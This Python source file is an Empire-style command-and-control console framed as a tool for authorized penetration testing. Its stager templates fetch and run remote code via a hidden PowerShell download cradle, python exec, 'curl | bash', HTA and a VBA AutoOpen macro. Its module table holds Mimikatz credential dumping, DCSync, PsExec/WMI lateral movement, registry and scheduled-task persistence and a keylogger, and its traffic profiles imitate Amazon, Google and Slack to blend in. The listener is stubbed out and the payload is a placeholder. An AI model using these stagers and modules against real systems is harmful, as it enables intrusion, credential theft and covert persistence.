#!/usr/bin/env python3
"""
c2_manager.py - Empire-Style C2 & Agent Management System
Command and Control infrastructure for authorized penetration testing

WARNING: This tool is for authorized security testing only.
Unauthorized use is illegal and unethical.
"""

import socket
import threading
import time
import json
import base64
import hashlib
import uuid
import os
import struct
from datetime import datetime, timedelta
from typing import Dict, List, Any, Optional, Callable, Tuple
from dataclasses import dataclass, field, asdict
from enum import Enum
from queue import Queue
import http.server
import socketserver


###############################################################################
# ENUMS AND CONSTANTS
###############################################################################

class AgentStatus(Enum):
    INITIALIZING = "initializing"
    ACTIVE = "active"
    SLEEPING = "sleeping"
    LOST = "lost"
    DEAD = "dead"


class ListenerType(Enum):
    HTTP = "http"
    HTTPS = "https"
    TCP = "tcp"
    DNS = "dns"
    SMB = "smb"


class TaskStatus(Enum):
    QUEUED = "queued"
    SENT = "sent"
    COMPLETED = "completed"
    FAILED = "failed"


###############################################################################
# DATA STRUCTURES
###############################################################################

@dataclass
class Agent:
    """Represents a managed agent/implant"""
    id: str
    name: str
    hostname: str
    username: str
    internal_ip: str
    external_ip: str
    os_info: str
    arch: str
    process_name: str
    process_id: int
    language: str  # powershell, python, csharp
    listener_id: str
    checkin_time: str
    last_seen: str
    status: str
    jitter: float
    delay: int
    kill_date: str
    working_hours: str
    high_integrity: bool
    info: Dict[str, Any] = field(default_factory=dict)
    task_queue: List[str] = field(default_factory=list)


@dataclass
class C2Listener:
    """Command and Control Listener"""
    id: str
    name: str
    listener_type: str
    bind_ip: str
    port: int
    host: str  # External/callback host
    status: str  # running, stopped
    ssl: bool
    profile: str
    created_at: str
    agents: List[str] = field(default_factory=list)
    options: Dict[str, Any] = field(default_factory=dict)


@dataclass
class Task:
    """Task to be executed by an agent"""
    id: str
    agent_id: str
    task_type: str
    command: str
    created_at: str
    status: str
    result: str = ""
    completed_at: str = ""


@dataclass
class Credential:
    """Captured credential"""
    id: str
    domain: str
    username: str
    password: str
    password_hash: str
    credential_type: str  # plaintext, hash, ticket
    host: str
    source: str  # mimikatz, hashdump, keylog
    captured_at: str
    notes: str = ""


###############################################################################
# C2 PROFILE TEMPLATES
###############################################################################

C2_PROFILES = {
    "default": {
        "name": "Default",
        "description": "Standard HTTP/S profile",
        "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "headers": {
            "Accept": "text/html,application/xhtml+xml,application/xml",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate"
        },
        "get_uri": "/news/",
        "post_uri": "/login/",
        "jitter": 0.2,
        "delay": 5
    },
    "amazon": {
        "name": "Amazon Profile",
        "description": "Mimics Amazon traffic patterns",
        "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0",
        "headers": {
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-US,en;q=0.5",
            "Connection": "keep-alive"
        },
        "get_uri": "/s/ref=nb_sb_noss",
        "post_uri": "/ap/signin",
        "jitter": 0.3,
        "delay": 10
    },
    "google": {
        "name": "Google Profile",
        "description": "Mimics Google search traffic",
        "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0",
        "headers": {
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-US,en;q=0.9"
        },
        "get_uri": "/search?q=",
        "post_uri": "/gen_204",
        "jitter": 0.1,
        "delay": 3
    },
    "slack": {
        "name": "Slack Profile",
        "description": "Mimics Slack API traffic",
        "user_agent": "Slackbot 1.0",
        "headers": {
            "Content-Type": "application/json",
            "Authorization": "Bearer xoxb-fake-token"
        },
        "get_uri": "/api/rtm.connect",
        "post_uri": "/api/chat.postMessage",
        "jitter": 0.05,
        "delay": 2
    }
}


###############################################################################
# POST-EXPLOITATION MODULES
###############################################################################

POST_EXPLOITATION_MODULES = {
    # Situational Awareness
    "situational_awareness/host/computerdetails": {
        "name": "Get Computer Details",
        "description": "Gets detailed computer information",
        "platform": "windows",
        "command": "Get-WmiObject Win32_ComputerSystem | Select-Object *"
    },
    "situational_awareness/host/wmi": {
        "name": "WMI Query",
        "description": "Execute WMI query",
        "platform": "windows",
        "command": "Get-WmiObject -Query '{query}'"
    },
    "situational_awareness/network/arpscan": {
        "name": "ARP Scan",
        "description": "Scans the local network via ARP",
        "platform": "windows",
        "command": "arp -a"
    },
    "situational_awareness/network/portscan": {
        "name": "Port Scan",
        "description": "Scans ports on target hosts",
        "platform": "multi",
        "command": "Invoke-Portscan -Hosts {hosts} -Ports {ports}"
    },

    # Credential Access
    "credentials/mimikatz/logonpasswords": {
        "name": "Mimikatz LogonPasswords",
        "description": "Runs Mimikatz sekurlsa::logonpasswords",
        "platform": "windows",
        "command": "Invoke-Mimikatz -Command 'sekurlsa::logonpasswords'"
    },
    "credentials/mimikatz/sam": {
        "name": "Mimikatz SAM Dump",
        "description": "Dumps SAM database",
        "platform": "windows",
        "command": "Invoke-Mimikatz -Command 'lsadump::sam'"
    },
    "credentials/mimikatz/dcsync": {
        "name": "DCSync",
        "description": "DCSync attack to replicate credentials",
        "platform": "windows",
        "command": "Invoke-Mimikatz -Command 'lsadump::dcsync /user:{user}'"
    },

    # Lateral Movement
    "lateral_movement/invoke_psexec": {
        "name": "Invoke-PSExec",
        "description": "Execute commands via PSExec",
        "platform": "windows",
        "command": "Invoke-PsExec -ComputerName {target} -Command {command}"
    },
    "lateral_movement/invoke_wmi": {
        "name": "Invoke-WMI",
        "description": "Execute commands via WMI",
        "platform": "windows",
        "command": "Invoke-WmiMethod -ComputerName {target} -Class Win32_Process -Name Create -ArgumentList {command}"
    },
    "lateral_movement/invoke_smbexec": {
        "name": "Invoke-SMBExec",
        "description": "Execute commands via SMB",
        "platform": "windows",
        "command": "Invoke-SMBExec -Target {target} -Command {command}"
    },

    # Persistence
    "persistence/elevated/registry": {
        "name": "Registry Persistence",
        "description": "Creates registry run key persistence",
        "platform": "windows",
        "command": "Set-ItemProperty -Path 'HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name '{name}' -Value '{command}'"
    },
    "persistence/elevated/schtask": {
        "name": "Scheduled Task Persistence",
        "description": "Creates scheduled task for persistence",
        "platform": "windows",
        "command": "schtasks /create /tn '{name}' /tr '{command}' /sc onlogon"
    },
    "persistence/elevated/wmi": {
        "name": "WMI Event Persistence",
        "description": "Creates WMI event subscription",
        "platform": "windows",
        "command": "Invoke-WMIPersistence -EventName '{name}' -Command '{command}'"
    },

    # Privilege Escalation
    "privesc/powerup/allchecks": {
        "name": "PowerUp All Checks",
        "description": "Runs all PowerUp privilege escalation checks",
        "platform": "windows",
        "command": "Invoke-AllChecks"
    },
    "privesc/getsystem": {
        "name": "Get System",
        "description": "Attempts to get SYSTEM privileges",
        "platform": "windows",
        "command": "Invoke-GetSystem"
    },

    # Collection
    "collection/screenshot": {
        "name": "Screenshot",
        "description": "Takes a screenshot",
        "platform": "multi",
        "command": "Get-Screenshot"
    },
    "collection/clipboard": {
        "name": "Clipboard Contents",
        "description": "Gets clipboard contents",
        "platform": "windows",
        "command": "Get-Clipboard"
    },
    "collection/keylog": {
        "name": "Keylogger",
        "description": "Starts keylogging",
        "platform": "windows",
        "command": "Start-KeyLogger -Duration {duration}"
    },

    # Exfiltration
    "exfiltration/compress": {
        "name": "Compress Files",
        "description": "Compresses files for exfiltration",
        "platform": "multi",
        "command": "Compress-Archive -Path {path} -DestinationPath {output}"
    }
}


###############################################################################
# STAGER TEMPLATES
###############################################################################

STAGER_TEMPLATES = {
    "powershell_base64": """
powershell -nop -w hidden -enc {encoded_payload}
""",

    "powershell_download": """
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://{host}:{port}/{uri}')"
""",

    "python_oneliner": """
python -c "import urllib.request,base64;exec(base64.b64decode(urllib.request.urlopen('http://{host}:{port}/{uri}').read()))"
""",

    "bash_oneliner": """
curl -s http://{host}:{port}/{uri} | bash
""",

    "hta": """
<script language="VBScript">
  Set shell = CreateObject("Wscript.Shell")
  shell.Run "powershell -nop -w hidden -enc {encoded_payload}", 0
  self.close
</script>
""",

    "vba_macro": """
Sub AutoOpen()
    Dim cmd As String
    cmd = "powershell -nop -w hidden -enc {encoded_payload}"
    Shell cmd, vbHide
End Sub
"""
}


###############################################################################
# C2 MANAGER CORE
###############################################################################

class C2Manager:
    """
    Empire-style Command and Control Manager

    Provides:
    - Listener management
    - Agent management
    - Task queuing and execution
    - Credential storage
    - Post-exploitation modules
    """

    def __init__(self, callback: Callable = None):
        self.callback = callback or (lambda msg, level: None)
        self.listeners: Dict[str, C2Listener] = {}
        self.agents: Dict[str, Agent] = {}
        self.tasks: Dict[str, Task] = {}
        self.credentials: Dict[str, Credential] = {}
        self.current_agent: Optional[Agent] = None
        self.listener_threads: Dict[str, threading.Thread] = {}

    def log(self, message: str, level: str = "info"):
        """Log a message"""
        self.callback(message, level)

    # -------------------------------------------------------------------------
    # LISTENER MANAGEMENT
    # -------------------------------------------------------------------------

    def create_listener(self, name: str, listener_type: str = "http",
                       bind_ip: str = "0.0.0.0", port: int = 80,
                       host: str = None, profile: str = "default",
                       ssl: bool = False) -> str:
        """Create a new listener"""
        listener_id = str(uuid.uuid4())[:8]

        # Get local IP if host not specified
        if not host:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.connect(("8.8.8.8", 80))
                host = s.getsockname()[0]
                s.close()
            except:
                host = "127.0.0.1"

        listener = C2Listener(
            id=listener_id,
            name=name,
            listener_type=listener_type,
            bind_ip=bind_ip,
            port=port,
            host=host,
            status="stopped",
            ssl=ssl,
            profile=profile,
            created_at=datetime.now().isoformat()
        )

        self.listeners[listener_id] = listener
        self.log(f"Listener '{name}' created: {listener_type}://{host}:{port}", "success")
        return listener_id

    def start_listener(self, listener_id: str) -> bool:
        """Start a listener"""
        if listener_id not in self.listeners:
            self.log(f"Listener not found: {listener_id}", "error")
            return False

        listener = self.listeners[listener_id]

        if listener.status == "running":
            self.log(f"Listener already running: {listener.name}", "warning")
            return False

        listener.status = "running"
        self.log(f"Listener '{listener.name}' started on {listener.bind_ip}:{listener.port}", "success")

        # In a real implementation, this would start the actual listener
        # For safety, we just update status
        return True

    def stop_listener(self, listener_id: str) -> bool:
        """Stop a listener"""
        if listener_id not in self.listeners:
            return False

        self.listeners[listener_id].status = "stopped"
        self.log(f"Listener stopped: {self.listeners[listener_id].name}", "info")
        return True

    def delete_listener(self, listener_id: str) -> bool:
        """Delete a listener"""
        if listener_id not in self.listeners:
            return False

        self.stop_listener(listener_id)
        name = self.listeners[listener_id].name
        del self.listeners[listener_id]
        self.log(f"Listener deleted: {name}", "info")
        return True

    def list_listeners(self) -> List[Dict[str, Any]]:
        """List all listeners"""
        return [asdict(l) for l in self.listeners.values()]

    # -------------------------------------------------------------------------
    # AGENT MANAGEMENT
    # -------------------------------------------------------------------------

    def register_agent(self, hostname: str, username: str, internal_ip: str,
                      external_ip: str, os_info: str, arch: str,
                      process_name: str, process_id: int,
                      language: str, listener_id: str,
                      high_integrity: bool = False) -> str:
        """Register a new agent"""
        agent_id = str(uuid.uuid4())[:8]
        name = f"agent_{agent_id}"

        agent = Agent(
            id=agent_id,
            name=name,
            hostname=hostname,
            username=username,
            internal_ip=internal_ip,
            external_ip=external_ip,
            os_info=os_info,
            arch=arch,
            process_name=process_name,
            process_id=process_id,
            language=language,
            listener_id=listener_id,
            checkin_time=datetime.now().isoformat(),
            last_seen=datetime.now().isoformat(),
            status="active",
            jitter=0.2,
            delay=5,
            kill_date="",
            working_hours="",
            high_integrity=high_integrity
        )

        self.agents[agent_id] = agent

        if listener_id in self.listeners:
            self.listeners[listener_id].agents.append(agent_id)

        self.log(f"New agent registered: {name} ({username}@{hostname})", "success")
        return agent_id

    def interact(self, agent_id: str) -> bool:
        """Interact with an agent"""
        if agent_id not in self.agents:
            self.log(f"Agent not found: {agent_id}", "error")
            return False

        self.current_agent = self.agents[agent_id]
        self.log(f"Interacting with agent: {self.current_agent.name}", "success")
        return True

    def rename_agent(self, agent_id: str, new_name: str) -> bool:
        """Rename an agent"""
        if agent_id not in self.agents:
            return False

        old_name = self.agents[agent_id].name
        self.agents[agent_id].name = new_name
        self.log(f"Agent renamed: {old_name} -> {new_name}", "info")
        return True

    def kill_agent(self, agent_id: str) -> bool:
        """Kill an agent"""
        if agent_id not in self.agents:
            return False

        self.agents[agent_id].status = "dead"
        self.log(f"Agent killed: {self.agents[agent_id].name}", "warning")
        return True

    def remove_agent(self, agent_id: str) -> bool:
        """Remove an agent from tracking"""
        if agent_id not in self.agents:
            return False

        name = self.agents[agent_id].name
        del self.agents[agent_id]
        self.log(f"Agent removed: {name}", "info")
        return True

    def list_agents(self) -> List[Dict[str, Any]]:
        """List all agents"""
        return [asdict(a) for a in self.agents.values()]

    def get_agent_info(self, agent_id: str) -> Optional[Dict[str, Any]]:
        """Get detailed agent information"""
        if agent_id not in self.agents:
            return None
        return asdict(self.agents[agent_id])

    def update_agent_checkin(self, agent_id: str):
        """Update agent last seen time"""
        if agent_id in self.agents:
            self.agents[agent_id].last_seen = datetime.now().isoformat()

    # -------------------------------------------------------------------------
    # TASK MANAGEMENT
    # -------------------------------------------------------------------------

    def create_task(self, agent_id: str, task_type: str, command: str) -> str:
        """Create a task for an agent"""
        if agent_id not in self.agents:
            self.log(f"Agent not found: {agent_id}", "error")
            return ""

        task_id = str(uuid.uuid4())[:8]

        task = Task(
            id=task_id,
            agent_id=agent_id,
            task_type=task_type,
            command=command,
            created_at=datetime.now().isoformat(),
            status="queued"
        )

        self.tasks[task_id] = task
        self.agents[agent_id].task_queue.append(task_id)

        self.log(f"Task {task_id} created for agent {agent_id}", "info")
        return task_id

    def shell(self, agent_id: str, command: str) -> str:
        """Execute a shell command on an agent"""
        return self.create_task(agent_id, "shell", command)

    def get_pending_tasks(self, agent_id: str) -> List[Task]:
        """Get pending tasks for an agent"""
        pending = []
        for task_id in self.agents.get(agent_id, Agent("","","","","","","","","",0,"","","","","",0,"","",False)).task_queue:
            if task_id in self.tasks and self.tasks[task_id].status == "queued":
                pending.append(self.tasks[task_id])
        return pending

    def complete_task(self, task_id: str, result: str, success: bool = True):
        """Mark a task as completed"""
        if task_id not in self.tasks:
            return

        self.tasks[task_id].status = "completed" if success else "failed"
        self.tasks[task_id].result = result
        self.tasks[task_id].completed_at = datetime.now().isoformat()

        self.log(f"Task {task_id} completed", "success" if success else "error")

    def list_tasks(self, agent_id: str = None) -> List[Dict[str, Any]]:
        """List tasks, optionally filtered by agent"""
        tasks = []
        for task in self.tasks.values():
            if agent_id is None or task.agent_id == agent_id:
                tasks.append(asdict(task))
        return tasks

    # -------------------------------------------------------------------------
    # POST-EXPLOITATION
    # -------------------------------------------------------------------------

    def run_module(self, agent_id: str, module_id: str, options: Dict[str, Any] = None) -> str:
        """Run a post-exploitation module on an agent"""
        if module_id not in POST_EXPLOITATION_MODULES:
            self.log(f"Module not found: {module_id}", "error")
            return ""

        if agent_id not in self.agents:
            self.log(f"Agent not found: {agent_id}", "error")
            return ""

        module = POST_EXPLOITATION_MODULES[module_id]
        command = module["command"]

        # Substitute options into command
        if options:
            for key, value in options.items():
                command = command.replace(f"{{{key}}}", str(value))

        task_id = self.create_task(agent_id, f"module:{module_id}", command)
        self.log(f"Running module {module['name']} on agent {agent_id}", "info")
        return task_id

    def list_modules(self, category: str = None) -> List[Dict[str, Any]]:
        """List available post-exploitation modules"""
        modules = []
        for module_id, module in POST_EXPLOITATION_MODULES.items():
            if category is None or module_id.startswith(category):
                modules.append({
                    "id": module_id,
                    **module
                })
        return modules

    # -------------------------------------------------------------------------
    # CREDENTIAL MANAGEMENT
    # -------------------------------------------------------------------------

    def add_credential(self, domain: str, username: str, password: str = "",
                      password_hash: str = "", credential_type: str = "plaintext",
                      host: str = "", source: str = "") -> str:
        """Add a captured credential"""
        cred_id = str(uuid.uuid4())[:8]

        credential = Credential(
            id=cred_id,
            domain=domain,
            username=username,
            password=password,
            password_hash=password_hash,
            credential_type=credential_type,
            host=host,
            source=source,
            captured_at=datetime.now().isoformat()
        )

        self.credentials[cred_id] = credential
        self.log(f"Credential captured: {domain}\\{username}", "success")
        return cred_id

    def list_credentials(self) -> List[Dict[str, Any]]:
        """List all captured credentials"""
        return [asdict(c) for c in self.credentials.values()]

    def search_credentials(self, query: str) -> List[Dict[str, Any]]:
        """Search credentials"""
        results = []
        query = query.lower()
        for cred in self.credentials.values():
            if (query in cred.domain.lower() or
                query in cred.username.lower() or
                query in cred.host.lower()):
                results.append(asdict(cred))
        return results

    # -------------------------------------------------------------------------
    # STAGER GENERATION
    # -------------------------------------------------------------------------

    def generate_stager(self, listener_id: str, stager_type: str = "powershell_base64") -> str:
        """Generate a stager for a listener"""
        if listener_id not in self.listeners:
            return ""

        if stager_type not in STAGER_TEMPLATES:
            return ""

        listener = self.listeners[listener_id]
        profile = C2_PROFILES.get(listener.profile, C2_PROFILES["default"])

        # Build payload (placeholder - real implementation would generate actual payload)
        payload = f"# Stager for {listener.name}\n# Connect to {listener.host}:{listener.port}"

        # Encode if needed
        encoded_payload = base64.b64encode(payload.encode()).decode()

        # Generate stager from template
        stager = STAGER_TEMPLATES[stager_type].format(
            host=listener.host,
            port=listener.port,
            uri=profile["get_uri"],
            encoded_payload=encoded_payload
        )

        return stager

    def list_stagers(self) -> List[str]:
        """List available stager types"""
        return list(STAGER_TEMPLATES.keys())

    # -------------------------------------------------------------------------
    # UTILITY METHODS
    # -------------------------------------------------------------------------

    def get_stats(self) -> Dict[str, Any]:
        """Get C2 statistics"""
        active_agents = len([a for a in self.agents.values() if a.status == "active"])
        active_listeners = len([l for l in self.listeners.values() if l.status == "running"])

        return {
            "total_listeners": len(self.listeners),
            "active_listeners": active_listeners,
            "total_agents": len(self.agents),
            "active_agents": active_agents,
            "total_tasks": len(self.tasks),
            "completed_tasks": len([t for t in self.tasks.values() if t.status == "completed"]),
            "total_credentials": len(self.credentials),
            "available_modules": len(POST_EXPLOITATION_MODULES)
        }

    def export_data(self, filename: str = None) -> str:
        """Export all C2 data to JSON"""
        data = {
            "timestamp": datetime.now().isoformat(),
            "listeners": [asdict(l) for l in self.listeners.values()],
            "agents": [asdict(a) for a in self.agents.values()],
            "tasks": [asdict(t) for t in self.tasks.values()],
            "credentials": [asdict(c) for c in self.credentials.values()],
            "stats": self.get_stats()
        }

        if filename:
            with open(filename, 'w') as f:
                json.dump(data, f, indent=2)

        return json.dumps(data, indent=2)


###############################################################################
# C2 CONSOLE INTERFACE
###############################################################################

class C2Console:
    """
    Interactive console for C2 management
    Similar to Empire's console interface
    """

    BANNER = """
╔═══════════════════════════════════════════════════════════════════════════╗
║  ____  _   _ ____  ____  _     _____    ____ ____                         ║
║ |  _ \\| | | |  _ \\|  _ \\| |   | ____|  / ___|___ \\                        ║
║ | |_) | | | | |_) | |_) | |   |  _|   | |     __) |                       ║
║ |  __/| |_| |  _ <|  __/| |___| |___  | |___ / __/                        ║
║ |_|    \\___/|_| \\_\\_|   |_____|_____|  \\____|_____|                       ║
║                                                                           ║
║        COMMAND & CONTROL v1.0 - For Authorized Testing Only              ║
╚═══════════════════════════════════════════════════════════════════════════╝
    """

    def __init__(self):
        self.c2 = C2Manager(callback=self._console_log)
        self.current_menu = "main"

    def _console_log(self, message: str, level: str):
        """Console logging"""
        colors = {
            "info": "\033[94m[*]\033[0m",
            "success": "\033[92m[+]\033[0m",
            "warning": "\033[93m[!]\033[0m",
            "error": "\033[91m[-]\033[0m"
        }
        prefix = colors.get(level, "[*]")
        print(f"{prefix} {message}")

    def get_prompt(self) -> str:
        """Get current prompt"""
        if self.current_menu == "main":
            return "\033[91m(Purple C2)\033[0m > "
        elif self.current_menu == "listeners":
            return "\033[91m(Purple C2: listeners)\033[0m > "
        elif self.current_menu == "agents":
            if self.c2.current_agent:
                return f"\033[91m(Purple C2: agents/{self.c2.current_agent.name})\033[0m > "
            return "\033[91m(Purple C2: agents)\033[0m > "
        return "\033[91m(Purple C2)\033[0m > "

    def execute_command(self, command: str) -> str:
        """Execute a console command"""
        parts = command.strip().split()
        if not parts:
            return ""

        cmd = parts[0].lower()
        args = parts[1:]

        # Menu navigation
        if cmd == "main":
            self.current_menu = "main"
            return "Returning to main menu"
        elif cmd == "listeners":
            self.current_menu = "listeners"
            return "Switched to listeners menu"
        elif cmd == "agents":
            self.current_menu = "agents"
            return "Switched to agents menu"

        # Dispatch based on current menu
        if self.current_menu == "main":
            return self._main_commands(cmd, args)
        elif self.current_menu == "listeners":
            return self._listener_commands(cmd, args)
        elif self.current_menu == "agents":
            return self._agent_commands(cmd, args)

        return f"Unknown command: {cmd}"

    def _main_commands(self, cmd: str, args: List[str]) -> str:
        """Main menu commands"""
        output = []

        if cmd == "help":
            output = [
                "",
                "Main Menu Commands",
                "==================",
                "",
                "  listeners  - Switch to listeners menu",
                "  agents     - Switch to agents menu",
                "  stagers    - List available stagers",
                "  modules    - List post-exploitation modules",
                "  creds      - List captured credentials",
                "  stats      - Show C2 statistics",
                "  export     - Export all data to JSON",
                "  help       - Show this help",
                "  exit       - Exit the console",
                ""
            ]

        elif cmd == "stagers":
            stagers = self.c2.list_stagers()
            output = ["", "Available Stagers:", ""]
            for stager in stagers:
                output.append(f"  {stager}")
            output.append("")

        elif cmd == "modules":
            category = args[0] if args else None
            modules = self.c2.list_modules(category)
            output = ["", f"Post-Exploitation Modules ({len(modules)}):", ""]
            for module in modules:
                output.append(f"  {module['id']}")
                output.append(f"    {module['description']}")
                output.append("")

        elif cmd == "creds":
            creds = self.c2.list_credentials()
            if not creds:
                output = ["No credentials captured"]
            else:
                output = ["", "Captured Credentials:", "", "  Domain\\Username          Type        Host"]
                output.append("  " + "-" * 60)
                for cred in creds:
                    output.append(f"  {cred['domain']}\\{cred['username']:<20} {cred['credential_type']:<12} {cred['host']}")
                output.append("")

        elif cmd == "stats":
            stats = self.c2.get_stats()
            output = [
                "",
                "C2 Statistics",
                "=============",
                "",
                f"  Listeners:    {stats['active_listeners']}/{stats['total_listeners']} active",
                f"  Agents:       {stats['active_agents']}/{stats['total_agents']} active",
                f"  Tasks:        {stats['completed_tasks']}/{stats['total_tasks']} completed",
                f"  Credentials:  {stats['total_credentials']}",
                f"  Modules:      {stats['available_modules']} available",
                ""
            ]

        elif cmd == "export":
            filename = args[0] if args else "c2_export.json"
            self.c2.export_data(filename)
            output = [f"Data exported to {filename}"]

        elif cmd == "exit" or cmd == "quit":
            output = ["Goodbye!"]

        else:
            output = [f"Unknown command: {cmd}. Type 'help' for available commands."]

        return "\n".join(output)

    def _listener_commands(self, cmd: str, args: List[str]) -> str:
        """Listener menu commands"""
        output = []

        if cmd == "help":
            output = [
                "",
                "Listener Commands",
                "=================",
                "",
                "  list                    - List all listeners",
                "  create <name> [options] - Create a new listener",
                "  start <id>              - Start a listener",
                "  stop <id>               - Stop a listener",
                "  delete <id>             - Delete a listener",
                "  info <id>               - Show listener details",
                "  stager <id>             - Generate stager for listener",
                "  main                    - Return to main menu",
                ""
            ]

        elif cmd == "list":
            listeners = self.c2.list_listeners()
            if not listeners:
                output = ["No listeners configured"]
            else:
                output = ["", "Listeners:", "", "  ID       Name          Type   Host:Port          Status"]
                output.append("  " + "-" * 65)
                for l in listeners:
                    output.append(f"  {l['id']}  {l['name']:<14} {l['listener_type']:<6} {l['host']}:{l['port']:<8} {l['status']}")
                output.append("")

        elif cmd == "create":
            if not args:
                output = ["Usage: create <name> [type] [port]"]
            else:
                name = args[0]
                listener_type = args[1] if len(args) > 1 else "http"
                port = int(args[2]) if len(args) > 2 else 80
                listener_id = self.c2.create_listener(name, listener_type, port=port)
                output = [f"Listener created: {listener_id}"]

        elif cmd == "start":
            if not args:
                output = ["Usage: start <listener_id>"]
            else:
                self.c2.start_listener(args[0])
                output = []

        elif cmd == "stop":
            if not args:
                output = ["Usage: stop <listener_id>"]
            else:
                self.c2.stop_listener(args[0])
                output = []

        elif cmd == "delete":
            if not args:
                output = ["Usage: delete <listener_id>"]
            else:
                self.c2.delete_listener(args[0])
                output = []

        elif cmd == "stager":
            if not args:
                output = ["Usage: stager <listener_id> [type]"]
            else:
                stager_type = args[1] if len(args) > 1 else "powershell_base64"
                stager = self.c2.generate_stager(args[0], stager_type)
                if stager:
                    output = ["", "Generated Stager:", "", stager, ""]
                else:
                    output = ["Failed to generate stager"]

        else:
            return self._main_commands(cmd, args)

        return "\n".join(output)

    def _agent_commands(self, cmd: str, args: List[str]) -> str:
        """Agent menu commands"""
        output = []

        if cmd == "help":
            output = [
                "",
                "Agent Commands",
                "==============",
                "",
                "  list                - List all agents",
                "  interact <id>       - Interact with an agent",
                "  info <id>           - Show agent details",
                "  rename <id> <name>  - Rename an agent",
                "  kill <id>           - Kill an agent",
                "  remove <id>         - Remove agent from tracking",
                "",
                "When interacting with an agent:",
                "  shell <cmd>         - Execute shell command",
                "  upload <file>       - Upload file to agent",
                "  download <file>     - Download file from agent",
                "  usemodule <module>  - Run a post-exploitation module",
                "  tasks               - List tasks for this agent",
                "  back                - Stop interacting",
                "",
                "  main                - Return to main menu",
                ""
            ]

        elif cmd == "list":
            agents = self.c2.list_agents()
            if not agents:
                output = ["No agents registered"]
            else:
                output = ["", "Agents:", "", "  ID       Name          User@Host                Status"]
                output.append("  " + "-" * 65)
                for a in agents:
                    user_host = f"{a['username']}@{a['hostname']}"
                    integrity = "*" if a['high_integrity'] else ""
                    output.append(f"  {a['id']}  {a['name']:<14} {user_host:<24} {a['status']}{integrity}")
                output.append("")

        elif cmd == "interact":
            if not args:
                output = ["Usage: interact <agent_id>"]
            else:
                self.c2.interact(args[0])
                output = []

        elif cmd == "back":
            self.c2.current_agent = None
            output = ["Agent interaction ended"]

        elif cmd == "shell":
            if not self.c2.current_agent:
                output = ["No agent selected. Use 'interact <id>' first."]
            elif not args:
                output = ["Usage: shell <command>"]
            else:
                command = " ".join(args)
                task_id = self.c2.shell(self.c2.current_agent.id, command)
                output = [f"Task {task_id} queued"]

        elif cmd == "usemodule":
            if not self.c2.current_agent:
                output = ["No agent selected. Use 'interact <id>' first."]
            elif not args:
                output = ["Usage: usemodule <module_id>"]
            else:
                task_id = self.c2.run_module(self.c2.current_agent.id, args[0])
                if task_id:
                    output = [f"Module task {task_id} queued"]
                else:
                    output = ["Failed to run module"]

        elif cmd == "tasks":
            if not self.c2.current_agent:
                output = ["No agent selected"]
            else:
                tasks = self.c2.list_tasks(self.c2.current_agent.id)
                if not tasks:
                    output = ["No tasks for this agent"]
                else:
                    output = ["", "Tasks:", "", "  ID       Type              Status"]
                    output.append("  " + "-" * 50)
                    for t in tasks:
                        output.append(f"  {t['id']}  {t['task_type']:<18} {t['status']}")
                    output.append("")

        elif cmd == "info":
            agent_id = args[0] if args else (self.c2.current_agent.id if self.c2.current_agent else None)
            if not agent_id:
                output = ["Usage: info <agent_id>"]
            else:
                info = self.c2.get_agent_info(agent_id)
                if info:
                    output = [
                        "",
                        f"Agent: {info['name']}",
                        "=" * 40,
                        "",
                        f"  ID:          {info['id']}",
                        f"  Hostname:    {info['hostname']}",
                        f"  Username:    {info['username']}",
                        f"  Internal IP: {info['internal_ip']}",
                        f"  External IP: {info['external_ip']}",
                        f"  OS:          {info['os_info']}",
                        f"  Arch:        {info['arch']}",
                        f"  Process:     {info['process_name']} ({info['process_id']})",
                        f"  Language:    {info['language']}",
                        f"  High Int:    {info['high_integrity']}",
                        f"  Delay/Jitter: {info['delay']}s / {info['jitter']}",
                        f"  First Seen:  {info['checkin_time']}",
                        f"  Last Seen:   {info['last_seen']}",
                        f"  Status:      {info['status']}",
                        ""
                    ]
                else:
                    output = ["Agent not found"]

        else:
            return self._main_commands(cmd, args)

        return "\n".join(output)


###############################################################################
# MAIN
###############################################################################

if __name__ == "__main__":
    console = C2Console()
    print(console.BANNER)

    # Demo
    print("\n[Demo] Creating a listener...")
    print(console.execute_command("listeners"))
    print(console.execute_command("create demo http 8080"))
    print(console.execute_command("list"))

    print("\n[Demo] Showing stats...")
    print(console.execute_command("main"))
    print(console.execute_command("stats"))

    print("\n[Demo] Listing modules...")
    print(console.execute_command("modules credentials"))
